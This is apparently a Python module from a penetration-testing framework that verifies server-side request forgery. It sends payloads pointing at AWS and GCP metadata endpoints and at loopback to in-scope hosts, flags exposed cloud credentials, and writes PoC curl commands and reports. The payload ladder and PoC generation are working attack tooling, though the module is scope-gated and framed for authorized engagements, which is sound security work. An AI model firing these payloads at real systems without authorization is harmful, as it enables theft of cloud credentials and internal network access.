#!/usr/bin/env python3
"""verify/ssrf.py -- SSRF verification against an UNDERTOW engagement's own
recon output.

    python3 verify/ssrf.py <engagement_folder> [--timeout 10] [--delay 0.2]
                           [--max-candidates 150] [--no-browser]

Same explicitly-invoked, scope-gated pattern as verify/xss.py, sqli.py and
lfi.py (see verify/common.py's docstring and CLAUDE.md's "verify/" section).
It sends real fetch payloads at in-scope hosts -- confirm the engagement's
authorization covers active exploitation testing first. Egress is only ever
pointed at loopback / link-local metadata addresses (never third-party
hosts).

Methodology, per scope-gated (url, param) candidate:

  1. Control request: the parameter is given an unresolvable external URL
     (http://utw-ssrf-control.invalid/). Its response is the "no hit"
     baseline -- any metadata signature already present here is never
     treated as a finding (soft-404 / always-fetches-something guard).

  2. Probe payload ladder, one payload at a time:
       http://169.254.169.254/latest/meta-data/   (AWS IMDS)
       http://metadata.google.internal/computeMetadata/v1/   (GCP metadata)
       http://127.0.0.1/ , http://localhost/       (loopback)
     POST candidates are sent form-encoded first, then as a JSON body if the
     form attempt showed no signal (JSON-only fetch/webhook APIs).

  3. CONFIRMED only when the response carries a distinctive cloud-metadata
     content signature (AWS IMDS AccessKeyId/SecretAccessKey/AWS-HMAC,
     ami-id/instance-id, IAM security-credentials; GCP computeMetadata/
     Metadata-Flavor) that the control response did not contain -- HTML-
     entity-escaped wrappers (XML feed relays) are unescaped before matching.
     A bare 200, an echoed URL, or a timeout is never confirmation.

  4. Loopback probes that return an HTML document the control response did
     not contain are reported as needs_manual_review (a real internal-fetch
     signal, but a fetched HTML page alone is not a distinctive enough
     signature to call confirmed without metadata content).

Synthetic `=FUZZ` placeholder params (Stage 6b's gf-triage URL construction,
e.g. /api/v1/fetch?url=FUZZ&dest=FUZZ&...) are dropped from the probe
request: they are our own scaffolding, not real app input, and an app that
prioritises an earlier alias would otherwise resolve "FUZZ" instead of the
payload (the exact shadowing seen on Northstar's /api/v1/fetch?url=FUZZ...).

Output: Loot/verification/ssrf/ssrf_verification.txt + .json + an overview
all_findings.html (screenshots embedded, parameter, one-click PoC URL), plus
one folder per confirmed finding under Loot/verification/ssrf/ with its own
poc.html + screenshot.png.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import random
import re
import shlex
import string
import sys
import time
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlsplit, urlunsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


# --------------------------------------------------------------- signatures

_CONTROL_URL = "http://utw-ssrf-control.invalid/"
_FETCHED_DOC_RE = re.compile(r"<html\b|<!doctype\s+html|<title\b", re.IGNORECASE)
_AWS_KEY_RE = re.compile(r"ASIA[A-Z0-9]{16}")
# A GCP metadata signature must include a GCP-specific content key -- none of
# these appear in the probe URL itself, so a plain URL echo can't match.
_GCP_KEY_RE = re.compile(
    r"project-id|projectid|serviceaccounts|instance-id|numericprojectid|"
    r"instance/attributes|service-accounts", re.IGNORECASE)


def _scrub_payload(text: str, payload: str) -> str:
    """Remove our own payload string from the response body before signature
    matching: endpoints that echo the supplied URL back (reflected-parameter
    pages, JSON error bodies) would otherwise match signatures that are just
    substrings of the payload we sent (the GCP probe URL contains
    "computeMetadata", which false-positived every echoing page)."""
    if not payload:
        return text
    variants = {payload, html.unescape(payload), payload.replace("/", "\\/"),
                quote(payload, safe="")}
    out = text
    for variant in variants:
        if variant:
            out = out.replace(variant, "")
    return out


def _snippet(text: str, needles: tuple[str, ...]) -> str:
    low = text.lower()
    for needle in needles:
        i = low.find(needle.lower())
        if i != -1:
            return text[max(0, i - 20): i + 90].replace("\n", " ").strip()[:140]
    return ""


def detect_metadata_signature(text: str, payload: str = "") -> dict | None:
    """Distinctive cloud-instance-metadata content signature in a response
    body, or None. Our own payload is scrubbed from the text first, then the
    remainder is checked raw and HTML-entity-unescaped (XML/HTML relay
    wrappers escape the quotes and tags of the fetched body)."""
    if not text:
        return None
    clean = _scrub_payload(text, payload)
    for blob in (clean, html.unescape(clean)):
        low = blob.lower()
        if (("accesskeyid" in low and ("secretaccesskey" in low or "aws-hmac" in low))
                or (_AWS_KEY_RE.search(blob) and "accesskeyid" in low)
                or ("ami-id" in low and "instance-id" in low)
                or ("iam/security-credentials" in low and "meta-data" in low)):
            return {"kind": "AWS instance metadata (IMDS)",
                    "match": _snippet(blob, ("AccessKeyId", "ami-id", "security-credentials"))}
        if "computemetadata" in low and _GCP_KEY_RE.search(blob):
            return {"kind": "GCP instance metadata",
                    "match": _snippet(blob, ("project-id", "instance-id", "serviceAccounts"))}
        if "metadata-flavor" in low and "google" in low and _GCP_KEY_RE.search(blob):
            return {"kind": "GCP instance metadata",
                    "match": _snippet(blob, ("project-id", "instance-id", "Metadata-Flavor"))}
    return None


def detect_loopback_content(text: str, control_text: str) -> dict | None:
    """A fetched HTML document in the loopback probe's response that the
    control response did not contain -- real internal-fetch signal, but not
    distinctive enough on its own to call confirmed (returns a
    needs_manual_review hint). Skipped when the control response is itself an
    HTML page (the endpoint just renders pages for any input)."""
    if not text:
        return None
    probe_unesc = html.unescape(text)
    if _FETCHED_DOC_RE.search(html.unescape(control_text or "")):
        return None
    m = _FETCHED_DOC_RE.search(probe_unesc)
    if not m:
        return None
    i = m.start()
    return {"kind": "loopback/internal document",
            "match": probe_unesc[max(0, i - 10): i + 90].replace("\n", " ").strip()[:140]}


# --------------------------------------------------------------- probe ladder

SSRF_PAYLOADS = [
    ("aws_metadata", "http://169.254.169.254/latest/meta-data/"),
    ("gcp_metadata", "http://metadata.google.internal/computeMetadata/v1/"),
    ("loopback_127", "http://127.0.0.1/"),
    ("loopback_localhost", "http://localhost/"),
]


def probe_url(cand: "common.Candidate", value: str) -> str:
    """cand.url with `cand.param` set to `value`, dropping other params whose
    value is the synthetic "FUZZ" placeholder (Stage 6b's gf triage, not real
    app input) so an app that prioritises an earlier alias cannot resolve
    "FUZZ" instead of the payload."""
    parts = urlsplit(cand.url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rendered: list[str] = []
    replaced = False
    for k, v in pairs:
        if k == cand.param and not replaced:
            rendered.append(f"{quote(k)}={quote(value, safe='')}")
            replaced = True
        elif k == cand.param:
            continue
        elif v == "FUZZ":
            continue
        else:
            rendered.append(f"{quote(k)}={quote(v, safe='')}")
    if not replaced:
        rendered.append(f"{quote(cand.param)}={quote(value, safe='')}")
    return urlunsplit(parts._replace(query="&".join(rendered)))


def _post_fields(cand: "common.Candidate", value: str) -> dict[str, str]:
    data: dict[str, str] = {}
    for k, v in parse_qsl(urlsplit(cand.url).query, keep_blank_values=True):
        if k == cand.param:
            data[k] = value
        elif v != "FUZZ":
            data[k] = v
    if cand.param not in data:
        data[cand.param] = value
    return data


def send_probe(session, cand: "common.Candidate", hosts: set[str], value: str,
               timeout: float) -> list[tuple[str, dict | None, str | None]]:
    """One payload attempt. Returns [(mode, response_capture, error)].
    GET candidates get one GET; POST candidates are tried form-encoded first
    and as a JSON body second (JSON-only fetch/webhook APIs)."""
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        if not common.is_inscope_url(base, hosts):
            return [("form", None, "off-scope probe URL")]
        data = _post_fields(cand, value)
        out: list[tuple[str, dict | None, str | None]] = []
        for mode, kwargs in (("form", {"data": data}), ("json", {"json": data})):
            try:
                resp = session.post(base, timeout=timeout, allow_redirects=True, **kwargs)
            except (requests.exceptions.RequestException, ValueError) as exc:
                out.append((mode, None, str(exc)))
                continue
            out.append((mode, {"url": base, "status": resp.status_code,
                               "text": resp.text, "length": len(resp.content)}, None))
        return out
    url = probe_url(cand, value)
    if not common.is_inscope_url(url, hosts):
        return [("GET", None, "off-scope probe URL")]
    try:
        resp = common.get_inscope(session, url, hosts, timeout=timeout)
    except (requests.exceptions.RequestException, ValueError) as exc:
        return [("GET", None, str(exc))]
    return [("GET", {"url": url, "status": resp.status_code,
                     "text": resp.text, "length": len(resp.content)}, None)]


def build_poc_curl(cand: "common.Candidate", value: str, mode: str, probe: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        if mode == "json":
            payload = json.dumps(_post_fields(cand, value))
            return (f"curl -sk -X POST -H 'Content-Type: application/json' "
                    f"-d {shlex.quote(payload)} {shlex.quote(base)}")
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={value}')} {shlex.quote(base)}")
    return f"curl -sk {shlex.quote(probe)}"


def run_candidate(session, cand: "common.Candidate", hosts: set[str],
                  timeout: float, delay: float) -> dict:
    attempts: list[dict] = []
    time.sleep(delay)
    ctrl = send_probe(session, cand, hosts, _CONTROL_URL, timeout)
    control_text = ""
    for mode, cap, err in ctrl:
        rec = {"variant": "control", "mode": mode, "payload": _CONTROL_URL}
        if err or cap is None:
            rec["error"] = err or "no response"
        else:
            rec.update(status=cap["status"], length=cap["length"])
            control_text += "\n" + cap["text"]
        attempts.append(rec)
    control_sig = detect_metadata_signature(control_text, _CONTROL_URL)
    if control_sig:
        return {"confirmed": False, "verdict": "needs_manual_review",
                "review_reason": ("benign control request already returned a "
                                  f"metadata-like signature ({control_sig['kind']}) -- "
                                  "always-fetches-something behaviour, not SSRF"),
                "attempts": attempts}

    review_hit = None
    for variant, payload in SSRF_PAYLOADS:
        time.sleep(delay)
        responses = send_probe(session, cand, hosts, payload, timeout)
        for mode, cap, err in responses:
            rec = {"variant": variant, "mode": mode, "payload": payload}
            if err or cap is None:
                rec["error"] = err or "no response"
                attempts.append(rec)
                continue
            rec.update(status=cap["status"], length=cap["length"])
            sig = detect_metadata_signature(cap["text"], payload)
            if sig:
                rec["signature"] = sig["kind"]
            attempts.append(rec)
            if sig:
                return {
                    "confirmed": True, "verdict": "confirmed_ssrf",
                    "variant": variant, "payload": payload, "mode": mode,
                    "probe_url": cap["url"], "signature_kind": sig["kind"],
                    "signature": sig["match"],
                    "response_preview": cap["text"][:400],
                    "attempts": attempts,
                }
            if variant.startswith("loopback") and review_hit is None:
                lb = detect_loopback_content(cap["text"], control_text)
                if lb:
                    rec["loopback_content"] = lb["kind"]
                    review_hit = {"variant": variant, "mode": mode,
                                  "payload": payload, "probe_url": cap["url"],
                                  "signature_kind": lb["kind"],
                                  "signature": lb["match"]}
    if review_hit:
        return {"confirmed": False, "verdict": "needs_manual_review",
                "review_reason": ("loopback probe returned an HTML document the control "
                                  "response did not contain (possible internal fetch) -- "
                                  "metadata probe did not confirm; verify manually"),
                "review_hit": review_hit, "attempts": attempts}
    return {"confirmed": False, "verdict": "no_signal", "attempts": attempts}


# --------------------------------------------------------------- PoC documents

def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    host = urlsplit(cand.url).hostname or cand.url
    esc_param = html.escape(cand.param)
    esc_url = html.escape(cand.url)
    esc_curl = html.escape(row["poc_curl"])
    esc_payload = html.escape(row["evidence_payload"])
    esc_sig_kind = html.escape(row.get("signature_kind") or "cloud metadata")
    esc_sig = html.escape(row.get("evidence_signature") or "")
    description = (
        f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} makes the server "
        "fetch an attacker-supplied URL: pointing it at <code>"
        f"{esc_payload}</code> returned a <code>{esc_sig_kind}</code> response containing "
        "instance-metadata credentials/content, which the benign control request never showed."
    )
    impact = (
        "An attacker can use this endpoint to reach internal services and cloud instance metadata "
        "from the server's network position -- reading IAM/instance credentials (and from there "
        "cloud account access), probing internal-only hosts and admin interfaces, or reaching "
        "internal APIs not exposed externally. Payloads sent to produce this PoC only point at "
        "loopback / link-local metadata addresses (no third-party egress); further exploitation "
        "was not attempted and should proceed only under this engagement's written authorization."
    )
    poc_block = (
        f"<pre><code>{esc_curl}</code></pre>"
        f"<p>Metadata signature (<code>{esc_sig_kind}</code>): <code>{esc_sig}</code></p>"
    )
    steps = [
        "Run the PoC command above from a terminal with network access to the target "
        "(reproduces the confirming request standalone).",
        "Compare the response against a baseline request using the parameter's original value.",
        f"Observe the {esc_sig_kind} content in the response body (signature above) -- the "
        "server fetched the supplied URL on its own behalf.",
    ]
    environment = [
        "curl (or any HTTP client)",
        f"Target: {html.escape(host)}",
        f"Fetch payload: {esc_payload}",
    ]
    evidence_block = ""
    if row.get("screenshot"):
        evidence_block = (
            '<div class="evidence"><h3>Evidence</h3>'
            "<p>Screenshot of the server's response to the PoC request:</p>"
            '<img src="screenshot.png" alt="SSRF PoC response screenshot"></div>'
        )
    return common.render_poc_html(
        title=f"SSRF PoC - {host}",
        vuln_type="Server-Side Request Forgery (SSRF)",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity="High", description=description, impact=impact,
        poc_block=poc_block, steps=steps, environment=environment,
        evidence_block=evidence_block,
    )


ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
img.shot{display:block;max-width:100%;border:1px solid var(--border);border-radius:6px;margin-top:8px}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        shot = ""
        if r.get("screenshot"):
            p = root / r["screenshot"]
            try:
                data = base64.b64encode(p.read_bytes()).decode("ascii")
                shot = f'<img class="shot" src="data:image/png;base64,{data}" alt="screenshot">'
            except OSError:
                pass
        actions = []
        if r.get("poc_url"):
            actions.append(
                f'<a class="btn primary" href="{html.escape(r["poc_url"], quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        kind = html.escape(str(r.get("signature_kind") or ""))
        ev = html.escape(str(r.get("evidence_name") or ""))
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">confirmed</span>
      <span class="badge ev">{kind}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))} &middot; payload {ev}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_signature") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("poc_curl") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
    {shot}
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed SSRF findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed SSRF findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed SSRF findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def _safe_text(s: str) -> str:
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/ssrf.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-browser", action="store_true",
                    help="skip the response screenshot capture")
    args = ap.parse_args()

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/ssrf.py sends live fetch payloads at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "ssrf", hosts)
    if not candidates:
        print("no SSRF candidates found (checked Loot/vuln_candidates/ssrf.txt, "
              "Loot/x8.txt / Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    browser_ok = not args.no_browser and common.browser_available()
    if not browser_ok and not args.no_browser:
        print("[*] no chromium+chromedriver found -- confirmed findings get a PoC curl + poc.html, "
              "no screenshot")

    session = common.build_session()
    report_rows: list[dict] = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url[:110]} param={cand.param} "
              f"(source: {cand.source})")
        try:
            result = run_candidate(session, cand, hosts, args.timeout, args.delay)
        except Exception as exc:  # noqa: BLE001 -- one bad target must cost one row
            result = {"error": f"{type(exc).__name__}: {exc}", "attempts": []}
        base_row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "confirmed": False, "verdict": None,
            "technique": "ssrf_fetch", "signature_kind": None,
            "evidence_name": None, "evidence_payload": None,
            "evidence_signature": None, "poc_curl": None, "poc_url": None,
            "screenshot": None, "poc_html": None,
        }
        if "error" in result and result.get("error"):
            base_row.update(verdict="request_error", error=result["error"])
            print(f"    -> request error: {result['error']}")
            report_rows.append(base_row)
            continue
        if result.get("confirmed"):
            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "ssrf", finding_index,
                                                host, cand.param)
            mode = result["mode"]
            probe_url = result["probe_url"]
            poc_curl = build_poc_curl(cand, result["payload"], mode, probe_url)
            base_row.update(
                confirmed=True, verdict="confirmed_ssrf",
                signature_kind=result["signature_kind"],
                evidence_name=result["variant"],
                evidence_payload=result["payload"],
                evidence_signature=result["signature"],
                poc_curl=poc_curl,
                poc_url=probe_url if cand.method == "GET" and mode == "GET" else None,
                response_preview=result.get("response_preview"),
                attempts=result.get("attempts", []),
            )
            print(f"    -> CONFIRMED ({result['variant']}, mode={mode}): "
                  f"{result['signature_kind']} content in response")
            print(f"       PoC: {poc_curl}")
            if browser_ok and cand.method == "GET" and mode == "GET":
                time.sleep(args.delay)
                png_path = finding_dir / "screenshot.png"
                sres = common.browser_screenshot(probe_url, png_path, args.timeout)
                if sres.get("saved"):
                    base_row["screenshot"] = str(png_path.relative_to(root)).replace("\\", "/")
                    print("       screenshot saved")
                elif sres.get("error"):
                    print(f"       screenshot capture error: {sres['error']}")
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(build_poc_html(cand, base_row, probe_url),
                                     encoding="utf-8")
            base_row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {base_row['poc_html']}")
        else:
            base_row.update(verdict=result.get("verdict") or "no_signal",
                            review_reason=result.get("review_reason"),
                            attempts=result.get("attempts", []))
            print(f"    -> verdict: {base_row['verdict']}"
                  + (f" ({base_row['review_reason']})" if base_row.get("review_reason") else ""))
        report_rows.append(base_row)

    out_dir = root / "Loot" / "verification" / "ssrf"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "ssrf_verification.json"
    out_txt = out_dir / "ssrf_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/ssrf.py -- active SSRF verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: confirmed_ssrf (cloud-metadata content signature in the response, "
        "absent from the benign control response) | no_signal | needs_manual_review "
        "(loopback probe returned an HTML document the control did not -- possible "
        "internal fetch, not metadata-grade proof) | request_error.",
        "Payloads only target loopback / link-local metadata addresses; no third-party egress.",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if row.get("error"):
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  verdict: {row['verdict']}")
        if row.get("review_reason"):
            lines.append(f"  review reason: {row['review_reason']}")
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (variant: {row['evidence_name']}, "
                         f"signature: {row['signature_kind']}): {_safe_text(row['evidence_payload'])}")
            lines.append(f"  signature: {_safe_text(row['evidence_signature'])}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("poc_url"):
                lines.append(f"  one-click PoC URL: {row['poc_url']}")
            if row.get("screenshot"):
                lines.append(f"  screenshot: {row['screenshot']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for a in row.get("attempts", []):
            if "error" in a:
                lines.append(f"    [{a['variant']}/{a.get('mode', '')}] request error: "
                             f"{_safe_text(a['error'])}")
                continue
            lines.append(f"    [{a['variant']}/{a.get('mode', '')}] status={a.get('status')} "
                         f"len={a.get('length')} signature={a.get('signature')}")
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
